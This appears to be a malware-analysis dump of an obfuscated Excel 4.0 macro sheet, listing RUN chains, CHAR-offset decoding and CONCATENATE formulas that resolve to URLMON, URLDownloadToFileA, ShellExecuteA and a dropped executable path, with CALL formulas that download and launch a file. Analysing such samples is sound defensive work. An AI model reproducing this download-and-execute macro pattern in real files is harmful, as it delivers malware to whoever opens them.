                 0006     31 FORMULA : Cell Formula - R1006C64 len=9 ptgRef R1078C244 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     56 FORMULA : Cell Formula - R1006C185 len=34 ptgRefV R165C150 ptgRefV R561C99 ptgRefV R1057C89 ptgRefV R485C57 ptgRefV R573C148 ptgRefV R579C186 ptgFuncVarV args 6 func CONCATENATE (0x0150)
                 "0207      9 STRING : String Value of a Formula - b'URLMON'"
                 0006     31 FORMULA : Cell Formula - R1024C100 len=9 ptgRef R1936C227 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1024C155 len=12 ptgRefV R1231C186 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1028C233 len=12 ptgRefV R689C244 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1032C39 len=12 ptgRefV R1159C17 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1043C90 len=12 ptgRefV R466C23 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1044C37 len=12 ptgRefV R577C148 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1045C37 len=9 ptgRef R10C194 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1045C42 len=9 ptgRef R1741C74 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1047C116 len=9 ptgRef R334C2 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1053C177 len=9 ptgRef R1849C97 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1057C89 len=12 ptgRefV R1727C249 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1069C199 len=9 ptgRef R517C97 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1072C4 len=9 ptgRef R144C179 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1074C100 len=12 ptgRefV R994C229 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1089C185 len=9 ptgRef R1696C48 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1100C13 len=12 ptgRefV R1789C44 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1101C13 len=9 ptgRef R1377C158 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1113C58 len=9 ptgRef R87C63 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1115C225 len=12 ptgRefV R1155C38 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1116C222 len=12 ptgRefV R796C79 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1116C225 len=9 ptgRef R743C2 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1117C177 len=9 ptgRef R1427C164 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1122C163 len=12 ptgRefV R779C13 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1123C163 len=9 ptgRef R505C134 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1126C42 len=9 ptgRef R787C23 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1131C41 len=12 ptgRefV R661C129 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1136C63 len=9 ptgRef R1674C242 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1139C39 len=12 ptgRefV R63C159 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1140C39 len=9 ptgRef R439C224 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1151C212 len=12 ptgRefV R1120C247 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1152C212 len=9 ptgRef R1115C225 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1152C222 len=9 ptgRef R426C51 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1159C154 len=12 ptgRefV R1134C106 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1160C154 len=9 ptgRef R1255C131 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1173C32 len=12 ptgRefV R1028C119 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006    171 FORMULA : Cell Formula - R1175C203 len=149 ptgRefV R48C77 ptgRefV R877C225 ptgRefV R606C232 ptgRefV R702C186 ptgRefV R605C39 ptgRefV R1951C76 ptgRefV R8C156 ptgRefV R1043C90 ptgRefV R745C145 ptgRefV R1661C105 ptgRefV R1770C216 ptgRefV R1309C164 ptgRefV R376C78 ptgRefV R188C134 ptgRefV R717C39 ptgRefV R1131C41 ptgRefV R1912C148 ptgRefV R523C122 ptgRefV R117C167 ptgRefV R1173C32 ptgRefV R1116C222 ptgRefV R1780C231 ptgRefV R1486C43 ptgRefV R942C101 ptgRefV R910C189 ptgRefV R1268C150 ptgRefV R491C208 ptgRefV R765C248 ptgRefV R1670C203 ptgFuncVarV args 29 func CONCATENATE (0x0150)
                 "0207     32 STRING : String Value of a Formula - b'C:\\\\jhbtqNj\\\\IOKVYnJ\\\\KUdYCRk.ex'"
                 0006     31 FORMULA : Cell Formula - R1185C163 len=9 ptgRef R702C68 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1192C95 len=12 ptgRefV R62C190 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1199C197 len=12 ptgRefV R1739C135 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1200C197 len=9 ptgRef R340C90 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1202C206 len=12 ptgRefV R1920C69 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1216C64 len=12 ptgRefV R1935C171 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1217C90 len=9 ptgRef R1314C48 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1217C180 len=12 ptgRefV R1867C198 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1236C177 len=9 ptgRef R1843C43 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1255C131 len=12 ptgRefV R1546C83 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1256C131 len=9 ptgRef R1863C80 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1258C40 len=12 ptgRefV R1200C92 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1261C95 len=12 ptgRefV R285C28 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1263C86 len=12 ptgRefV R1400C83 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1268C150 len=12 ptgRefV R108C227 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1275C1 len=9 ptgRef R1566C43 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1279C75 len=9 ptgRef R1465C152 ptgFuncVarV args 1 func RUN (0x8011)
                 0006    116 FORMULA : Cell Formula - R1280C212 len=94 ptgRefV R1575C141 ptgRefV R1216C64 ptgRefV R1623C60 ptgRefV R1032C39 ptgRefV R1989C220 ptgRefV R1202C206 ptgRefV R836C55 ptgRefV R78C220 ptgRefV R798C129 ptgRefV R1192C95 ptgRefV R1356C211 ptgRefV R930C102 ptgRefV R1514C223 ptgRefV R1258C40 ptgRefV R1406C63 ptgRefV R127C94 ptgRefV R1785C156 ptgRefV R307C27 ptgFuncVarV args 18 func CONCATENATE (0x0150)
                 "0207     21 STRING : String Value of a Formula - b'URLDownloadToFileA'"
                 0006     31 FORMULA : Cell Formula - R1284C87 len=9 ptgRef R1446C143 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1284C210 len=12 ptgRefV R1429C166 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1286C10 len=12 ptgRefV R389C127 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1287C10 len=9 ptgRef R1151C212 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1290C209 len=12 ptgRefV R377C194 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1306C115 len=9 ptgRef R1847C97 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1306C135 len=12 ptgRefV R927C195 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1307C135 len=9 ptgRef R1044C37 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1309C164 len=12 ptgRefV R563C226 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1314C48 len=9 ptgRef R1117C177 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1333C204 len=9 ptgRef R1786C187 ptgFuncVarV args 1 func RUN (0x8011)
                 '0006     58 FORMULA : Cell Formula - R1335C127 len=36 ptgRefV R998C18 ptgRef R770C183 ptgStr "JCJ" ptgStr "C:\\jhbtqNj" ptgInt 0 ptgFuncVarV args 5 func CALL (0x0096) '
                 0006     31 FORMULA : Cell Formula - R1336C127 len=9 ptgRef R1805C174 ptgFuncVarV args 1 func RUN (0x8011)
                 '0006     66 FORMULA : Cell Formula - R1337C127 len=44 ptgRefV R998C18 ptgRef R770C183 ptgStr "JCJ" ptgStr "C:\\jhbtqNj\\IOKVYnJ" ptgInt 0 ptgFuncVarV args 5 func CALL (0x0096) '
                 0006     68 FORMULA : Cell Formula - R1338C127 len=46 ptgRefV R677C232 ptgRef R960C165 ptgAttr ptgStr "JJCCJJ" ptgInt 0 ptgRef R54C54 ptgRef R728C9 ptgInt 0 ptgInt 0 ptgFuncVarV args 8 func CALL (0x0096)
                 0006     70 FORMULA : Cell Formula - R1339C127 len=48 ptgRefV R987C59 ptgRef R1962C214 ptgAttr ptgStr "JJCCCCJ" ptgInt 0 ptgRef R751C175 ptgRef R728C9 ptgMissArg ptgInt 0 ptgInt 0 ptgFuncVarV args 9 func CALL (0x0096)
                 0006     26 FORMULA : Cell Formula - R1340C127 len=4 ptgFuncVarV args 0 func HALT (0x0036)
                 0006     34 FORMULA : Cell Formula - R1344C86 len=12 ptgRefV R124C94 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1345C86 len=9 ptgRef R916C49 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1356C211 len=12 ptgRefV R719C113 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1360C159 len=12 ptgRefV R1153C71 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1361C159 len=9 ptgRef R286C236 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1377C158 len=12 ptgRefV R541C203 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1378C158 len=9 ptgRef R303C88 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1382C44 len=9 ptgRef R774C76 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1386C170 len=9 ptgRef R670C94 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1398C83 len=9 ptgRef R1714C99 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1406C63 len=12 ptgRefV R1288C236 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1412C232 len=9 ptgRef R1386C170 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1419C4 len=12 ptgRefV R925C105 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1427C164 len=9 ptgRef R819C5 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1434C11 len=9 ptgRef R1069C199 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1446C143 len=9 ptgRef R1217C90 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1448C26 len=9 ptgRef R1701C109 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1457C74 len=12 ptgRefV R1481C179 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1461C196 len=12 ptgRefV R83C105 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1465C152 len=9 ptgRef R33C35 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1473C138 len=9 ptgRef R1985C225 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1486C43 len=12 ptgRefV R1800C175 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1492C115 len=9 ptgRef R1185C163 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1504C193 len=12 ptgRefV R447C150 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1514C223 len=12 ptgRefV R1628C184 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1515C40 len=12 ptgRefV R307C3 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1516C40 len=9 ptgRef R881C106 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1522C243 len=9 ptgRef R1716C36 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1525C148 len=9 ptgRef R554C88 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1557C230 len=9 ptgRef R535C158 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1566C43 len=9 ptgRef R465C157 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1566C169 len=9 ptgRef R463C84 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1575C141 len=12 ptgRefV R1287C189 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1580C119 len=12 ptgRefV R1680C88 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1582C20 len=12 ptgRefV R1190C129 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1586C73 len=12 ptgRefV R1624C27 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1590C91 len=12 ptgRefV R219C168 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1597C104 len=9 ptgRef R1448C26 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1598C194 len=12 ptgRefV R62C41 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1599C194 len=9 ptgRef R1100C13 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1606C210 len=12 ptgRefV R779C37 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1607C210 len=9 ptgRef R1199C197 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1617C204 len=12 ptgRefV R1006C230 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1623C60 len=12 ptgRefV R751C123 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1623C241 len=9 ptgRef R1848C49 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1625C15 len=9 ptgRef R951C24 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1640C183 len=12 ptgRefV R1633C44 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1644C92 len=12 ptgRefV R1295C165 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1660C134 len=9 ptgRef R1053C177 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1661C105 len=12 ptgRefV R441C175 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1670C203 len=12 ptgRefV R238C62 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1674C242 len=9 ptgRef R1698C247 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1680C52 len=9 ptgRef R1522C243 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1687C145 len=9 ptgRef R751C114 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1696C48 len=9 ptgRef R443C174 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1698C247 len=9 ptgRef R11C112 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1701C109 len=9 ptgRef R1136C63 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1714C99 len=9 ptgRef R844C28 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1716C36 len=9 ptgRef R568C37 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1730C16 len=9 ptgRef R1557C230 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1738C48 len=12 ptgRefV R914C43 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1741C74 len=9 ptgRef R643C157 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1751C186 len=12 ptgRefV R1529C228 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1759C204 len=12 ptgRefV R1371C38 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1760C204 len=9 ptgRef R688C235 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1770C216 len=12 ptgRefV R939C151 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1780C231 len=12 ptgRefV R1254C244 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1781C23 len=12 ptgRefV R1722C97 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1785C156 len=12 ptgRefV R360C240 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1786C187 len=9 ptgRef R790C36 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1792C121 len=12 ptgRefV R1175C194 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1793C121 len=9 ptgRef R1139C39 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     91 FORMULA : Cell Formula - R1793C135 len=69 ptgRefV R1457C74 ptgRefV R1751C186 ptgRefV R1800C5 ptgRefV R207C187 ptgRefV R1284C210 ptgRefV R487C51 ptgRefV R506C128 ptgRefV R1074C100 ptgRefV R24C203 ptgRefV R1949C137 ptgRefV R730C237 ptgRefV R1217C180 ptgRefV R480C31 ptgFuncVarV args 13 func CONCATENATE (0x0150)
                 "0207     16 STRING : String Value of a Formula - b'ShellExecuteA'"
                 0006     34 FORMULA : Cell Formula - R1800C5 len=12 ptgRefV R1299C106 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1805C174 len=12 ptgRefV R1282C181 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1806C46 len=12 ptgRefV R1703C26 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1806C174 len=9 ptgRef R266C141 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1813C159 len=9 ptgRef R1306C115 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1814C63 len=9 ptgRef R1275C1 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1830C61 len=9 ptgRef R1434C11 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1833C162 len=12 ptgRefV R144C173 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1834C162 len=9 ptgRef R1878C243 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1843C43 len=9 ptgRef R707C185 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1847C97 len=9 ptgRef R1680C52 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1848C49 len=9 ptgRef R1492C115 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1849C97 len=9 ptgRef R249C170 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1860C75 len=9 ptgRef R740C141 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     46 FORMULA : Cell Formula - R1860C209 len=24 ptgRefV R1590C91 ptgRefV R760C244 ptgRefV R564C57 ptgRefV R1028C233 ptgFuncVarV args 4 func CONCATENATE (0x0150)
                 "0207      7 STRING : String Value of a Formula - b'Open'"
                 0006     34 FORMULA : Cell Formula - R1863C80 len=12 ptgRefV R349C166 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1863C90 len=12 ptgRefV R190C181 ptgInt 617 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1864C80 len=9 ptgRef R170C112 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1867C94 len=9 ptgRef R893C144 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1869C244 len=9 ptgRef R1473C138 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1876C63 len=9 ptgRef R1089C185 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1878C243 len=12 ptgRefV R1145C199 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1879C243 len=9 ptgRef R248C58 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1912C3 len=12 ptgRefV R1198C19 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1912C148 len=12 ptgRefV R119C183 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1913C3 len=9 ptgRef R1159C154 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1915C164 len=9 ptgRef R1813C159 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1936C227 len=9 ptgRef R938C232 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     31 FORMULA : Cell Formula - R1937C14 len=9 ptgRef R1977C226 ptgFuncVarV args 1 func RUN (0x8011)
                 0006     34 FORMULA : Cell Formula - R1949C137 len=12 ptgRefV R905C186 ptgInt 500 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1951C76 len=12 ptgRefV R699C89 ptgInt 63 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     34 FORMULA : Cell Formula - R1952C150 len=12 ptgRefV R1022C95 ptgInt 545 ptgSub ptgFuncV CHAR (0x006f)
                 0207      4 STRING : String Value of a Formula -
                 0006     31 FORMULA : Cell Formula - R1953C150 len=9 ptgRef R276C64 ptgFuncVarV args 1 func RUN (0x8011)
